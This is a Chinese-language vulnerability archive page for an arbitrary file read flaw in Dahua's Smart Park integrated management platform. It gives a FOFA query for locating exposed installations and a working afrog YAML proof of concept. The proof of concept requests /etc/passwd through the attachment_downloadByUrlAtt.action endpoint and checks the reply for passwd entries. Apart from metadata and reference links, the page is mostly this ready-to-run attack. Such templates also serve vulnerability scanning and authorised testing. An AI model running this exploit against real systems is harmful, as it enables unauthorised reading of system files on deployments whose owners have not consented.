---
title: 'dahua-smart-downloadbyurlatt-fileread: 大华智慧园区管理平台任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-smart-downloadbyurlatt-fileread.yaml
biupoc_url: https://poc.biu.life/ti/nxj-E3uZ01CCpr3PGum7Yy1XXZyB7-JQ9yxvNQ6QvWQfMlI-tJwKliY09QRlovZCSzc0tpWfy0SCSLmuSOB1mlYfyIho_rH4q3W8AvdJkV2GphyepDOden4cMIZXxKMyVe15FdAGt5NMORBw_9-ZEphp
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://www.cnblogs.com/gloves7/p/18951898
- https://blog.csdn.net/2201_75756681/article/details/135405777
- https://github.com/MInggongK/dahuaExploitGUI
---

# dahua-smart-downloadbyurlatt-fileread: 大华智慧园区管理平台任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nxj-E3uZ01CCpr3PGum7Yy1XXZyB7-JQ9yxvNQ6QvWQfMlI-tJwKliY09QRlovZCSzc0tpWfy0SCSLmuSOB1mlYfyIho_rH4q3W8AvdJkV2GphyepDOden4cMIZXxKMyVe15FdAGt5NMORBw_9-ZEphp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="/WPMS" || body="src=\"/WPMS/asset/common/js/jsencrypt.min.js\""

## PoC

```yaml
id: dahua-smart-downloadbyurlatt-fileread

info:
  name: 大华智慧园区管理平台任意文件读取
  author: zan8in
  severity: critical
  description: |-
    fofa: body="/WPMS" || body="src=\"/WPMS/asset/common/js/jsencrypt.min.js\""
  reference:
    - https://mp.weixin.qq.com/s/uRhVl2XC5fTNKO8eDFFebA
  tags: dahua,fileread
  created: 2023/11/29

rules:
  r0:
    request:
      method: GET
      path: /portal/itc/attachment_downloadByUrlAtt.action?filePath=file:/etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-smart-downloadbyurlatt-fileread-大华智慧园区管理平台任意文件读取.yaml`](../../pocs/2025/2025_dahua-smart-downloadbyurlatt-fileread-大华智慧园区管理平台任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-smart-downloadbyurlatt-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://www.cnblogs.com/gloves7/p/18951898
- https://blog.csdn.net/2201_75756681/article/details/135405777
- https://github.com/MInggongK/dahuaExploitGUI
